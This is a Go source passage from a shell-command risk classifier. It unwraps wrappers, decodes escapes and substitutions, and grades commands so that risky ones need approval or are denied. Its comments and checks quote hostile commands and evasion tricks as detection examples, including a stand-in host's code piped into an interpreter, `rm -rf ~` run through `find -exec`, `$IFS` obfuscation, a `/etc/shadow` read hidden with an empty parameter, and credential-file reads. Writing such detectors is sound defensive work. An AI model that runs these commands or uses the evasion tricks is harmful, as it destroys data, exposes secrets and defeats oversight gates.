			out = append(out, s[i])
			i++
			continue
		}
		b, n, stop := decodeEchoEscape(s, i, inFormat)
		out = append(out, b...)
		if stop {
			return out, false
		}
		i += n
	}
	return out, true
}

// decodeEchoEscape decodes the single backslash escape starting at s[i] and
// returns its bytes and the number of input bytes it spans.
func decodeEchoEscape(s string, i int, inFormat bool) (out []byte, n int, stop bool) {
	if i+1 >= len(s) {
		return []byte{'\\'}, 1, false
	}
	c := s[i+1]
	switch {
	case c == 'a':
		return []byte{7}, 2, false
	case c == 'b':
		return []byte{8}, 2, false
	case c == 'f':
		return []byte{12}, 2, false
	case c == 'n':
		return []byte{10}, 2, false
	case c == 'r':
		return []byte{13}, 2, false
	case c == 't':
		return []byte{9}, 2, false
	case c == 'v':
		return []byte{11}, 2, false
	case c == 'e' || c == 'E':
		return []byte{27}, 2, false
	case c == 'c':
		return nil, 2, true
	case c == '\\' || c == '"' || c == '\'':
		return []byte{c}, 2, false
	case c == 'x' || c == 'u' || c == 'U':
		limit := 2
		switch c {
		case 'u':
			limit = 4
		case 'U':
			limit = 8
		}
		v, digits := 0, 0
		for digits < limit && i+2+digits < len(s) && isHexDigit(s[i+2+digits]) {
			v = v*16 + hexDigitValue(s[i+2+digits])
			digits++
		}
		if digits == 0 || (c != 'x' && v > unicode.MaxRune) {
			return []byte{'\\', c}, 2, false
		}
		if c == 'x' {
			return []byte{byte(v)}, 2 + digits, false
		}
		return utf8.AppendRune(nil, rune(v)), 2 + digits, false
	case c >= '0' && c <= '7':
		// printf formats take up to three octal digits including the
		// first; echo -e and %b take `\0` plus up to three more.
		start := i + 1
		if c == '0' && !inFormat {
			start = i + 2
		}
		v, digits := 0, 0
		for digits < 3 && start+digits < len(s) && s[start+digits] >= '0' && s[start+digits] <= '7' {
			v = v*8 + int(s[start+digits]-'0')
			digits++
		}
		return []byte{byte(v)}, start + digits - i, false
	}
	return []byte{'\\', c}, 2, false
}

func isHexDigit(b byte) bool {
	return (b >= '0' && b <= '9') || (b >= 'a' && b <= 'f') || (b >= 'A' && b <= 'F')
}

func hexDigitValue(b byte) int {
	switch {
	case b >= '0' && b <= '9':
		return int(b - '0')
	case b >= 'a' && b <= 'f':
		return int(b-'a') + 10
	}
	return int(b-'A') + 10
}

// printfOutput expands `printf FORMAT [ARG…]`: the format is decoded and
// re-applied until every argument is consumed. Directives it does not model
// (`*` widths, unknown conversions) report ok=false so the caller treats the
// output as undeterminable.
func printfOutput(args []string) (string, bool) {
	if len(args) == 0 {
		return "", true
	}
	format, rest := args[0], args[1:]
	var out []byte
	for {
		var consumed int
		var stop, ok bool
		out, consumed, stop, ok = printfPass(out, format, rest)
		if !ok {
			return "", false
		}
		if stop || consumed == 0 || consumed >= len(rest) || len(out) > 1<<16 {
			break
		}
		rest = rest[consumed:]
	}
	return string(out), true
}

// printfPass applies the format once, returning how many arguments the
// directives consumed and whether a `\c` escape ended the output.
func printfPass(out []byte, format string, rest []string) ([]byte, int, bool, bool) {
	consumed := 0
	next := func() string {
		if consumed < len(rest) {
			consumed++
			return rest[consumed-1]
		}
		return ""
	}
	for i := 0; i < len(format); i++ {
		switch c := format[i]; c {
		case '\\':
			b, n, stop := decodeEchoEscape(format, i, true)
			out = append(out, b...)
			if stop {
				return out, consumed, true, true
			}
			i += n - 1
		case '%':
			i++
			if i < len(format) && format[i] == '%' {
				out = append(out, '%')
				continue
			}
			for i < len(format) && strings.IndexByte("-+ #0123456789.", format[i]) >= 0 {
				i++
			}
			if i >= len(format) {
				return out, consumed, false, false
			}
			switch format[i] {
			case 's', 'q', 'd', 'i', 'u', 'x', 'X', 'o', 'e', 'E', 'f', 'F', 'g', 'G', 'a', 'A':
				out = append(out, next()...)
			case 'c':
				if arg := next(); arg != "" {
					_, n := utf8.DecodeRuneInString(arg)
					out = append(out, arg[:n]...)
				}
			case 'b':
				var cont bool
				out, cont = decodeEscapes(out, next(), false)
				if !cont {
					return out, consumed, true, true
				}
			default:
				return out, consumed, false, false
			}
		default:
			out = append(out, c)
		}
	}
	return out, consumed, false, true
}

// xargsDangerousVerb reports whether a verb invoked through pipe-fed xargs
// can turn an undeterminable piped path into destructive or system-level
// damage. For these the pipeline fails closed (Unknown) when the payload
// cannot be composed statically; benign verbs (grep, wc, …) are unaffected.
func xargsDangerousVerb(name string) bool {
	switch name {
	case "rm", "shred", "dd",
		"chmod", "chown", "chgrp", "chattr",
		"mv", "cp", "ln", "install", "tee":
		return true
	}
	return destructivePrefixes[name]
}

// classifyStage classifies a single pipe stage. It first strips leading
// execution wrappers (sudo/env/xargs/nohup/timeout/…) so the real command
// underneath is the one classified, while privileged wrappers still set a
// system_write floor. It then escalates for shell `-c` payloads, `find
// -exec`, and any reverse-shell or sensitive-resource tokens in the stage.
// pipedInto reports whether the stage's stdin comes from an upstream pipe, in
// which case feeding it to a shell interpreter is code execution.
func classifyStage(tokens []string, pipedInto bool) RiskClass {
	return classifyStageIn(tokens, pipedInto, nil)
}

// classifyStageIn is classifyStage with the working-directory context of the
// stage. A nil repo means the directory is unknown, so git verbs whose risk
// depends on the repository state fail closed.
func classifyStageIn(tokens []string, pipedInto bool, repo *gitRepoCtx) RiskClass {
	if len(tokens) == 0 {
		return Safe
	}
	// Bare `env` / `printenv` dumps the full process environment, including
	// secrets not covered by redaction patterns. Treat it as system_write so
	// it requires approval in interactive modes and is denied by default in
	// non-interactive mode.
	if isEnvironmentDump(tokens) {
		return SystemWrite
	}
	// Shell-builtin dumps: bare `set`, `export -p`, `declare -p`, and
	// `typeset -p` print the full environment / all shell variables,
	// including secrets not covered by redaction patterns. Same threat
	// as `env` / `printenv` → system_write.
	if builtinEnvDump(tokens) {
		return SystemWrite
	}
	cmdTokens, floor, envTails := unwrapWrappersTracked(tokens)
	cls := floor
	// The dump checks above only see the raw head token. A dump behind a
	// wrapper or assignment prefix (`FOO=1 env`, `nohup env`, `timeout 5 env`,
	// `env env`, `FOO=1 export -p`) prints the same environment.
	for _, tail := range envTails {
		if isEnvironmentDump(tail) {
			cls = worstOf(cls, SystemWrite)
		}
	}
	if len(cmdTokens) > 0 && (isEnvironmentDump(cmdTokens) || builtinEnvDump(cmdTokens)) {
		cls = worstOf(cls, SystemWrite)
	}
	if len(cmdTokens) > 0 {
		cls = worstOf(cls, classifyCommand(cmdTokens, repo))
		cls = worstOf(cls, exportedAssignmentRisk(cmdTokens))

		name := commandName(cmdTokens[0])
		// A shell interpreter that executes code: piped-in data (`… | bash`),
		// a -c payload, a script file, or a process substitution `<(curl …)`.
		if pipedShells[name] {
			if pipedInto {
				cls = worstOf(cls, CodeExecution)
			}
			if arg := shellInlineScript(cmdTokens); arg != "" {
				cls = worstOf(cls, CodeExecution)
				cls = worstOf(cls, Classify(arg))
			} else if shellHasOperand(cmdTokens) {
				cls = worstOf(cls, CodeExecution)
			}
		}
		// A code interpreter or embedded-shell tool fed from an upstream pipe
		// executes whatever it reads from stdin: `curl evil | python`,
		// `… | perl`, `… | node`, `… | awk -f -`. This is the non-shell analogue
		// of the `… | bash` case above and is equally code execution — without
		// it the stage would be classified only by the (network/safe) producer.
		if pipedInto && (isStdinExecInterpreter(name) || embeddedShellInterpreters[name]) {
			cls = worstOf(cls, CodeExecution)
		}
		// find … -exec/-execdir/-ok CMD runs an arbitrary command per match.
		if name == "find" && hasAny(cmdTokens, "-exec", "-execdir", "-ok", "-okdir") {
			cls = worstOf(cls, CodeExecution)
		}
		// The command each action runs is judged as a command of its own, so
		// `find . -exec rm -rf ~ \;` is as destructive as `rm -rf ~`.
		// Command strings that options hand to a shell (git -c core.pager=,
		// ssh -o ProxyCommand=, tar --to-command=, rsync -e, su -c) are
		// judged as command lines of their own.
		for _, payload := range commandStringPayloads(name, cmdTokens) {
			if inner := Classify(payload); inner != Unknown {
				cls = worstOf(cls, inner)
			}
		}
		cls = worstOf(cls, packageManagerSettingClass(name, cmdTokens))
		if parallelHasUnknownOption(tokens) {
			cls = worstOf(cls, Unknown)
		}
		cls = worstOf(cls, parallelOptionValueRisk(tokens))
		if name == "git" {
			// ext:: and fd:: remotes make git run a command or use an
			// inherited descriptor as its transport.
			for _, t := range cmdTokens[1:] {
				if l := strings.ToLower(t); strings.HasPrefix(l, "ext::") || strings.HasPrefix(l, "fd::") ||
					strings.Contains(l, "=ext::") || strings.Contains(l, "=fd::") ||
					// url.<ext::cmd>.insteadOf rewrites an ordinary URL to the
					// command transport; allowing the transport only exists to
					// enable it.
					strings.Contains(l, "url.ext::") || strings.Contains(l, "url.fd::") ||
					strings.Contains(l, "protocol.ext.allow=always") || strings.Contains(l, "protocol.allow=always") {
					cls = worstOf(cls, CodeExecution)
				}
			}
		}
		// Package and version managers that run a command for their caller.
		if runner := runnerCommand(name, cmdTokens); len(runner) > 0 {
			if name != "yarn" || yarnRunsBin(cmdTokens) {
				cls = worstOf(cls, CodeExecution)
			}
			if inner := classifyStageIn(runner, false, repo); inner != Unknown {
				cls = worstOf(cls, inner)
			}
			// A relative script run in a workspace the analysis cannot
			// locate has no file the read ledger could judge.
			if _, known, has := runnerDirectory(name, cmdTokens); has && !known && runnerRunsRelativeScript(runner) {
				cls = worstOf(cls, Unknown)
			}
		}
		// Command lines a runner hands to a shell (`npx -c CMD`,
		// `npm explore PKG -- CMD`).
		for _, line := range runnerCommandStrings(name, cmdTokens) {
			cls = worstOf(cls, CodeExecution)
			if inner := Classify(line); inner != Unknown {
				cls = worstOf(cls, inner)
			}
		}
		// Printing a registry credential reads the same secret as
		// `cat ~/.npmrc`.
		if packageConfigPrintsCredential(name, cmdTokens) {
			cls = worstOf(cls, SystemWrite)
		}
		// An action command the classifier cannot judge keeps the
		// code_execution floor rather than becoming unknown.
		leaves, over := execActionLeaves(name, cmdTokens)
		if over {
			cls = worstOf(cls, Unknown)
		}
		for _, payload := range leaves {
			if inner := classifyStageIn(payload, false, repo); inner != Unknown {
				cls = worstOf(cls, inner)
			}
		}
	}
	// Reverse-shell channels and sensitive resources can appear anywhere in
	// the stage (including behind redirects we don't fully parse). Display
	// verbs without an output redirect only print their operands — scanning
	// them as paths made `echo id_rsa` and `echo "see ~/.ssh docs"` prompt.
	display := len(cmdTokens) > 0 && displayVerbs[commandName(cmdTokens[0])] && !stageHasOutputRedirect(tokens)
	innerStart := len(tokens) - len(cmdTokens)
	for i, t := range tokens {
		if display {
			if i < innerStart || (i > 0 && (isRedirectToken(tokens[i-1]) || tokens[i-1] == "::::")) || strings.HasPrefix(t, "::::") {
				cls = worstOf(cls, classifyResourceToken(strings.TrimPrefix(t, "::::")))
			}
			continue
		}
		cls = worstOf(cls, classifyResourceToken(t))
	}
	return cls
}

// stageHasOutputRedirect reports whether tokens hold an output redirect that
// can create or modify a file (see redirectWritesFile).
func stageHasOutputRedirect(tokens []string) bool {
	for i, t := range tokens {
		if isRedirectToken(t) && redirectWritesFile(tokens, i) {
			return true
		}
	}
	return false
}

// redirectWritesFile reports whether the output redirect operator at
// tokens[i] can create or modify a file. Duplicating or closing a descriptor
// (`2>&1`, `>&2`, `2>&-`) opens nothing, and a stdio alias or discard device
// (`2>/dev/null`, `>/dev/stderr`) is not a file the command changes. A
// missing target, a digit operand of any other operator (`&>2` writes a file
// named 2), and every other target fail closed as a write.
func redirectWritesFile(tokens []string, i int) bool {
	if i+1 >= len(tokens) {
		return true
	}
	target := tokens[i+1]
	if tokens[i] == ">&" && (isAllDigits(target) || target == "-") {
		return false
	}
	return !isDirectBenignDevice(target)
}

// isStdinExecInterpreter reports whether name is a program that executes
// a script from stdin when fed a pipe. It covers the explicit set plus
// versioned names (`python3.12`, `lua5.4`) so `curl x | python3.12` is
// code_execution rather than unknown.
func isStdinExecInterpreter(name string) bool {
	if stdinExecInterpreters[name] {
		return true
	}
	if strings.HasPrefix(name, "python") {
		rest := strings.TrimPrefix(name, "python")
		if rest == "" || rest[0] == '3' || rest[0] == '2' {
			return true
		}
	}
	if strings.HasPrefix(name, "lua") {
		rest := strings.TrimPrefix(name, "lua")
		return rest == "" || (rest[0] >= '0' && rest[0] <= '9')
	}
	return false
}

// isScriptEvalInterpreter reports whether name is a language runtime that
// executes a script file or an inline -e/-c payload. Distinct from
// stdinExecInterpreters because that set includes bun/deno, which are
// package-manager CLIs first — `bun install` must not take the
// interpreterRunsCode path. lua/osascript/ipython live in the stdin set
// (pipe-fed execution) but were previously missing from codeEvalPrefixes,
// so `lua -e '…'` / `osascript -e '…'` / `ipython -c '…'` classified Safe.
func isScriptEvalInterpreter(name string) bool {
	if codeEvalPrefixes[name] {
		return true
	}
	switch name {
	case "luajit", "osascript", "ipython":
		return true
	}
	if strings.HasPrefix(name, "python") {
		rest := strings.TrimPrefix(name, "python")
		if rest == "" || rest[0] == '3' || rest[0] == '2' {
			return true
		}
	}
	if strings.HasPrefix(name, "lua") {
		rest := strings.TrimPrefix(name, "lua")
		return rest == "" || (rest[0] >= '0' && rest[0] <= '9')
	}
	return false
}

// builtinEnvDump reports whether tokens are a shell-builtin invocation
// that prints the environment or all shell variables: bare `set`,
// `set -o`, and `export`/`declare`/`typeset` with no operands (bare, or
// only flags such as `-p` / `-x`). Setting variables or options (`export FOO=bar`,
// `set -e`, `declare -i x=5`) is not a dump.
func builtinEnvDump(tokens []string) bool {
	if len(tokens) == 0 {
		return false
	}
	args := redirectFreeArguments(tokens[1:])
	switch commandName(tokens[0]) {
	case "set":
		if len(args) == 0 {
			return true
		}
		// `set -o` prints all options; `set -o errexit` sets one.
		return len(args) == 1 && args[0] == "-o"
	case "export", "declare", "typeset", "readonly":
		sawFunc := false
		flagOnly := true
		for _, t := range args {
			if strings.HasPrefix(t, "-") {
				if strings.ContainsAny(t, "fF") {
					sawFunc = true
				}
				continue
			}
			if isAssignment(t) {
				// `declare -x FOO=bar` declares, not dumps.
				flagOnly = false
				continue
			}
			// A name operand in print mode is a targeted query, not a dump.
			return false
		}
		// Flag-only `-p` / `-x` and bare `export` / `declare` / `typeset`
		// list every (exported) variable. Any assignment makes it a
		// declaration instead; only the function-listing flags (-f / -F)
		// print something other than variables.
		return flagOnly && !sawFunc
	}
	return false
}

// isEnvironmentDump reports whether tokens represent a bare `env` or
// `printenv` invocation whose only effect is to dump the process environment.
// `env FOO=bar cmd ...` is NOT a dump (the real command is classified
// separately after unwrapWrappers strips env); `env`, `env -i`,
// `env -u SECRET`, `env --unset=SECRET` (equals-form long options), and
// `printenv` are dumps.
// isEnvFlagCluster reports whether t is a short cluster of env's valueless
// flags (-iv, -0v).
func isEnvFlagCluster(t string) bool {
	if len(t) < 3 || t[0] != '-' || t[1] == '-' {
		return false
	}
	for _, c := range t[1:] {
		if c != 'i' && c != 'v' && c != '0' {
			return false
		}
	}
	return true
}

func isEnvironmentDump(tokens []string) bool {
	if len(tokens) == 0 {
		return false
	}
	name := commandName(tokens[0])
	if name == "printenv" {
		return printenvDumpsAll(tokens)
	}
	if name != "env" {
		return false
	}
	for i := 1; i < len(tokens); {
		t := tokens[i]
		if isAssignment(t) {
			i++
			continue
		}
		if t == "-i" || t == "--ignore-environment" ||
			t == "-0" || t == "--null" || t == "-v" || t == "--debug" ||
			t == "--ignore-signal" || t == "--block-signal" || t == "--default-signal" ||
			t == "--help" || t == "--version" || isEnvFlagCluster(t) {
			i++
			continue
		}
		if o, next, ok := wrapperSpecs["env"].valueOption(tokens, i); ok {
			if o.is("--split-string") && strings.TrimSpace(o.value) != "" {
				// -S STRING supplies the command env runs; it is not a
				// flag-only invocation, and unwrapWrappers classifies it.
				// An empty string supplies none.
				return false
			}
			i = next
			continue
		}
		// Equals-form long options carry their value inside the token
		// (`env --unset=HOME`, `env --chdir=/tmp`): they are env
		// manipulation, not the start of a wrapped command. unwrapWrappers
		// strips any dash-prefixed token as a wrapper flag, so recognising
		// them here too keeps both layers in agreement — a flag-only `env`
		// invocation (a pure environment dump) can no longer degrade to
		// Safe by hiding its flags inside equals-form tokens.
		if strings.HasPrefix(t, "--") && strings.Contains(t, "=") {
			i++
			continue
		}
		// Anything else is the real command being wrapped.
		return false
	}
	return true
}

// ── Normalisation (evasion neutralisation) ────────────────────────────
//
// normalize returns the command rewritten so the token-level pipeline can
// see through common evasion tricks, plus a list of additional commands
// that were extracted from $(...) / `...` substitutions. Each substitution
// is the body the shell would itself execute, so it must be classified in
// its own right.
//
// The transformations are intentionally conservative: each one matches a
// shell behaviour that is well-defined and not affected by the surrounding
// quoting style we already track.
func normalize(cmd string) (string, []string) {
	return normalizeOpts(cmd, reading{})
}

func normalizeOpts(cmd string, as reading) (string, []string) {
	cmd = consumeHeredocs(cmd)
	cmd = joinLineContinuationsOpts(cmd, as.dash)
	unsure := readsDifferently(cmd)
	cmd = stripCommentsOpts(cmd, as.dash)
	cmd = markEmptyKillPatterns(cmd)
	cmd = decodeANSIC(cmd)
	cmd = expandIFS(cmd)
	cmd = expandBraces(cmd)
	cmd, subs := extractSubstitutionsOpts(cmd, as)
	if unsure {
		subs = append(subs, unanalysableSubstitution)
	}
	cmd = stripCommandWrappers(cmd)
	cmd = collapseUnquotedBackslashes(cmd)
	return cmd, subs
}

// isShellStructuralKeyword reports whether w is a shell reserved word or
// delimiter token that changes control-flow parsing in findMatchingParenRec.
// Expansions (brace expansion and $IFS splitting) run after reserved-word
// recognition in POSIX sh and bash, so they can never synthesize these words
// as syntax.
func isShellStructuralKeyword(w string) bool {
	switch w {
	case "case", "in", "esac", "[[", "]]", "{", "}",
		"if", "then", "elif", "else", "while", "until", "do", "done", "fi",
		"for", "select", "!", "time", "coproc", "function":
		return true
	}
	return false
}

// expandIFS replaces $IFS / ${IFS} with a literal space. The shell expands
// $IFS to its default value (space/tab/newline) on word splitting, so
// `rm$IFS-rf$IFS/` runs as `rm -rf /`. We only expand IFS — other env
// vars may legitimately hold arbitrary values and replacing them blindly
// would create false negatives. Because reserved words are recognized before
// parameter expansion in POSIX sh and bash, `$IFS`/`${IFS}` glued immediately
// before or after a structural keyword (e.g. `${IFS}esac`, `esac$IFS`,
// `${IFS}in${IFS}]]`) can never synthesize a real keyword; quote the glued
// keyword without touching ordinary variable names like `$IFSin`/`$IFSesac`,
// variable names matching keywords like `$in$IFS`, double-quoted `$IFS`, or
// `${...}` closing braces.
func expandIFS(cmd string) string {
	if !strings.Contains(cmd, "IFS") {
		return cmd
	}
	isWordByte := func(b byte) bool {
		return (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9') || b == '_'
	}
	isGlueDelim := func(b byte) bool {
		return strings.IndexByte(" \t\n;|&()<>'\"$`\\", b) >= 0
	}
	isSep := func(b byte) bool {
		return strings.IndexByte(" \t\n;|&()<>", b) >= 0
	}
	oddBackslashesBefore := func(buf []byte, idx int) bool {
		n := 0
		for j := idx - 1; j >= 0 && buf[j] == '\\'; j-- {
			n++
		}
		return n%2 == 1
	}

	type ifsCaseFrame struct {
		frameDepth int
		state      byte // 'h'=header word, 'i'=in, 'p'=pattern start, 'c'=pattern cont, 'b'=body
	}
	var caseStack []ifsCaseFrame
	topCase := func(fd int) *ifsCaseFrame {
		if len(caseStack) > 0 && caseStack[len(caseStack)-1].frameDepth == fd {
			return &caseStack[len(caseStack)-1]
		}
		return nil
	}

	out := make([]byte, 0, len(cmd)+16)
	var lex shellLex
	prevClosedParam := false
	for i := 0; i < len(cmd); {
		unquoted := !lex.single && !lex.double
		nonCmd := lex.inNonCommandFrame()
		fd := len(lex.frames)
		if unquoted && !nonCmd {
			c := cmd[i]
			if cf := topCase(fd); cf != nil {
				switch cf.state {
				case 'h':
					if !isSep(c) {
						// Advance over the case subject word (may contain quotes/expansions).
						for i < len(cmd) && (lex.single || lex.double || len(lex.frames) > fd || !isSep(cmd[i])) {
							n := lex.advance(cmd, i)
							out = append(out, cmd[i:i+n]...)
							i += n
						}
						cf.state = 'i'
						prevClosedParam = false
						continue
					}
				case 'i':
					if !isSep(c) {
						if strings.HasPrefix(cmd[i:], "in") && (i+2 == len(cmd) || isSep(cmd[i+2])) {
							out = append(out, "in"...)
							i += 2
							cf.state = 'p'
							prevClosedParam = false
							continue
						}
						caseStack = caseStack[:len(caseStack)-1]
					}
				case 'p', 'c':
					if c == '(' && cf.state == 'p' {
						out = append(out, '(')
						i++
						cf.state = 'c'
						prevClosedParam = false
						continue
					}
					if c == ')' {
						// Case pattern closer `)` must not pop an enclosing `$(...)` frame.
						out = append(out, ')')
						i++
						cf.state = 'b'
						prevClosedParam = false
						continue
					}
					if cf.state == 'p' && strings.HasPrefix(cmd[i:], "esac") && (i+4 == len(cmd) || isSep(cmd[i+4])) &&
						(i == 0 || isSep(cmd[i-1])) {
						out = append(out, "esac"...)
						i += 4
						caseStack = caseStack[:len(caseStack)-1]
						prevClosedParam = false
						continue
					}
					if !isSep(c) && !strings.HasPrefix(cmd[i:], "$IFS") && !strings.HasPrefix(cmd[i:], "${IFS}") {
						cf.state = 'c'
					}
				case 'b':
					if c == ';' && i+1 < len(cmd) && (cmd[i+1] == ';' || cmd[i+1] == '&') {
						tlen := 2
						if i+2 < len(cmd) && cmd[i+1] == ';' && cmd[i+2] == '&' {
							tlen = 3
						}
						out = append(out, cmd[i:i+tlen]...)
						i += tlen
						cf.state = 'p'
						prevClosedParam = false
						continue
					}
					if strings.HasPrefix(cmd[i:], "esac") && (i+4 == len(cmd) || isSep(cmd[i+4])) &&
						(i == 0 || isSep(cmd[i-1])) {
						out = append(out, "esac"...)
						i += 4
						caseStack = caseStack[:len(caseStack)-1]
						prevClosedParam = false
						continue
					}
				}
			}
			if (topCase(fd) == nil || topCase(fd).state == 'b') &&
				strings.HasPrefix(cmd[i:], "case") && (i+4 == len(cmd) || isSep(cmd[i+4])) &&
				(i == 0 || isSep(cmd[i-1])) {
				out = append(out, "case"...)
				i += 4
				caseStack = append(caseStack, ifsCaseFrame{frameDepth: fd, state: 'h'})
				prevClosedParam = false
				continue
			}
		}
		if unquoted {
			ifsLen := 0
			if strings.HasPrefix(cmd[i:], "${IFS}") {
				ifsLen = len("${IFS}")
			} else if strings.HasPrefix(cmd[i:], "$IFS") && (i+4 >= len(cmd) || !isWordByte(cmd[i+4])) {
				ifsLen = len("$IFS")
			}
			if ifsLen > 0 {
				// Quote an unescaped structural keyword glued immediately before
				// this IFS token (e.g. `esac$IFS)` → `'esac' )`) in-place.
				// Never quote inside `${...}`/`$((...))`, after a `}` that just
				// closed `${...}`, after `$` (variable name like `$in$IFS`), or
				// after an odd run of backslashes (`\if$IFS`).
				if !nonCmd && !prevClosedParam {
					prevEnd := len(out)
					prevStart := prevEnd
					for prevStart > 0 && !isGlueDelim(out[prevStart-1]) {
						prevStart--
					}
					if prevStart < prevEnd &&
						(prevStart == 0 || out[prevStart-1] != '$') &&
						!oddBackslashesBefore(out, prevStart) &&
						isShellStructuralKeyword(string(out[prevStart:prevEnd])) {
						out = append(out, 0, 0)
						copy(out[prevStart+1:prevEnd+1], out[prevStart:prevEnd])
						out[prevStart] = '\''
						out[prevEnd+1] = '\''
					}
				}
				out = append(out, ' ')
				i += ifsLen
				prevClosedParam = false
				// Quote a structural keyword glued immediately after this IFS
				// token (e.g. `${IFS}esac`, `${IFS}in${IFS}]]`) without consuming
				// the next delimiter or `$`. Inside `${...}` / `$((...))` leave
				// closing braces and tokens unquoted so frame matching stays intact.
				if !nonCmd {
					nextStart := i
					nextEnd := i
					for nextEnd < len(cmd) && !isGlueDelim(cmd[nextEnd]) {
						nextEnd++
					}
					if nextEnd > nextStart && isShellStructuralKeyword(cmd[nextStart:nextEnd]) {
						out = append(out, '\'')
						out = append(out, cmd[nextStart:nextEnd]...)
						out = append(out, '\'')
						i = nextEnd
					}
				}
				continue
			}
		}
		prevFrames := len(lex.frames)
		prevTopKind := byte(0)
		if prevFrames > 0 {
			prevTopKind = lex.frames[prevFrames-1].kind
		}
		n := lex.advance(cmd, i)
		prevClosedParam = prevTopKind == '{' && len(lex.frames) < prevFrames
		for len(caseStack) > 0 && caseStack[len(caseStack)-1].frameDepth > len(lex.frames) {
			caseStack = caseStack[:len(caseStack)-1]
		}
		out = append(out, cmd[i:i+n]...)
		i += n
	}
	return string(out)
}

// extractSubstitutions pulls out $(...) and `...` substitutions and
// replaces each with a single safe placeholder token. The extracted
// bodies are returned as additional commands to classify.
//
// $(...) handling tracks nesting so $(echo $(echo rm)) extracts both the
// inner and outer bodies. Backticks do not nest in POSIX shells, so we
// just pair the next two unescaped backticks.
func extractSubstitutions(cmd string) (string, []string) {
	return extractSubstitutionsOpts(cmd, reading{})
}

func extractSubstitutionsOpts(cmd string, as reading) (string, []string) {
	budget := 8*len(cmd) + 4096
	return extractSubstitutionsBounded(cmd, &budget, 0, as)
}

// unanalysableSubstitution is the extra body recorded when substitution
// scanning exceeds its work bound. No such program exists, so the analysis of
// the body classifies Unknown and the command is denied by default.
const unanalysableSubstitution = "odek-unanalysable-substitution"

// maxArithNesting bounds how many nested $(( … )) levels are unwrapped in
// place; deeper arithmetic is treated as a command substitution, which the
// recursion-depth bound then fails closed.
const maxArithNesting = 8

// extractSubstitutionsBounded is extractSubstitutions with an explicit scan
// budget shared across nested arithmetic bodies. Matching a substitution
// costs its length and the scan then jumps past it, so well-formed input
// stays linear; unterminated openers that re-scan the tail are what exhaust
// the budget, and exhausting it records unanalysableSubstitution.
func extractSubstitutionsBounded(cmd string, budget *int, arith int, as reading) (string, []string) {
	var out strings.Builder
	var subs []string
	inDouble := false

	i := 0
	for i < len(cmd) {
		// Inside double quotes a backslash escapes the next character:
		// `\"` is a literal quote that must NOT toggle the double-quote
		// state (same for \\, \$, \`). Without this, a single escaped
		// quote desyncs the quote state and a later single-quoted span
		// can hide a substitution body from extraction.
		if cmd[i] == '\\' && inDouble && i+1 < len(cmd) &&
			(cmd[i+1] == '"' || cmd[i+1] == '\\' || cmd[i+1] == '$' || cmd[i+1] == '`') {
			out.WriteString(cmd[i : i+2])
			i += 2
			continue
		}
		// Double quotes toggle expansion context: inside them a `'` is data,
		// not a quote span (so an apostrophe in a double-quoted argument
		// cannot open a bogus single-quote span and hide later $()/backtick
		// bodies), while $(...) and `...` still expand and must be extracted.
		if cmd[i] == '"' {
			inDouble = !inDouble
			out.WriteByte(cmd[i])
			i++
			continue
		}
		// Skip over single-quoted spans — substitutions inside ' ... '
		// do not expand in real shells either.
		if cmd[i] == '\'' && !inDouble {
			j := strings.IndexByte(cmd[i+1:], '\'')
			if j < 0 {
				// Unterminated single quote. A real shell rejects the line,
				// but returning early here (the old behaviour) let a single
				// stray apostrophe — e.g. one inside a double-quoted
				// argument of an earlier token, or a \' escape — skip
				// extraction of every later $(...)/`...` body. Keep
				// scanning as if unquoted so those bodies are still
				// extracted and classified (fail-closed).
				out.WriteByte(cmd[i])
				i++
				continue
			}
			out.WriteString(cmd[i : i+1+j+1])
			i += 1 + j + 1
			continue
		}

		// Outside quotes a backslash escapes the next character: \' is a
		// literal quote (not a span opener) and \$ / \` are literal text
		// (not substitutions). Inside double quotes the main loop keeps
		// backslashes verbatim, matching shell behaviour closely enough —
		// any $(...) there still expands and is still extracted below.
		if cmd[i] == '\\' && !inDouble && i+1 < len(cmd) {
			out.WriteString(cmd[i : i+2])
			i += 2
			continue
		}
		// Positional parameters and $@ / $* are empty in a one-shot command
		// line, so glued into a word (`/e${9}tc/shadow`) they vanish and the
		// shell sees the plain path. A parameter that is a whole word of its
		// own is left as the dynamic operand it is.
		if !as.keepPositionals && cmd[i] == '$' {
			if n := emptyPositionalLen(cmd[i:]); n > 0 && (i > 0 && wordGlue(cmd[i-1]) || i+n < len(cmd) && wordGlue(cmd[i+n])) {
				i += n
				continue
			}
		}
		// $[ … ] is the legacy arithmetic expansion: its body is evaluated
		// like $(( … )), so a substitution in it runs even inside quotes.
		if cmd[i] == '$' && i+1 < len(cmd) && cmd[i+1] == '[' {
			if j, ok := matchingBracket(cmd, i+1, budget); ok {
				if arith >= maxArithNesting {
					return out.String(), append(subs, unanalysableSubstitution)
				}
				_, nested := extractSubstitutionsBounded(strings.ReplaceAll(cmd[i+2:j], "'", ""), budget, arith+1, as)
				subs = append(subs, nested...)
				out.WriteByte('0')
				i = j + 1
				continue
			}
			if *budget < 0 {
				return out.String(), append(subs, unanalysableSubstitution)
			}
		}
		// ${name:offset:length} and ${name[subscript]} evaluate the offset,
		// length and subscript arithmetically: a substitution there runs
		// even when the shell word quoted it. The expansion itself stays in
		// the stream; only the extra bodies are recorded.
		if cmd[i] == '$' && i+1 < len(cmd) && cmd[i+1] == '{' {
			if body, ok := arithmeticParamBody(cmd, i, budget); ok {
				_, nested := extractSubstitutionsBounded(body, budget, arith+1, as)
				subs = append(subs, nested...)
			} else if *budget < 0 {
				return out.String(), append(subs, unanalysableSubstitution)
			}
		}
		// $(...) command substitution and <(...) / >(...) process
		// substitution all run their body as a command. Treat them alike.
		if i+1 < len(cmd) && (cmd[i] == '$' || cmd[i] == '<' || cmd[i] == '>') && cmd[i+1] == '(' {
			j, ok := findMatchingParenWithDash(cmd, i+2, budget, as.dash)
			if *budget < 0 {
				return out.String(), append(subs, unanalysableSubstitution)
			}
			if ok && j < len(cmd) {
				body := cmd[i+2 : j]
				if cmd[i] == '$' {
					if inner, ok := arithmeticBody(body); ok && arith < maxArithNesting {
						// $(( … )) is arithmetic and runs nothing itself;
						// only a substitution nested in it can execute.
						// Bash treats the body as double-quoted: a `'` is literal
						// there and a substitution inside it still runs.
						_, nested := extractSubstitutionsBounded(strings.ReplaceAll(inner, "'", ""), budget, arith+1, as)
						subs = append(subs, nested...)
						out.WriteByte('0')
						i = j + 1
						continue
					}
				}
				subs = append(subs, body)
				value := as.substValue(body)
				if cmd[i] != '$' {
					value = procSubstToken
				}
				spliceSubstitution(&out, value, cmd, j+1)
				i = j + 1
				continue
			}
			// Unterminated — fall through and write literally.
		}

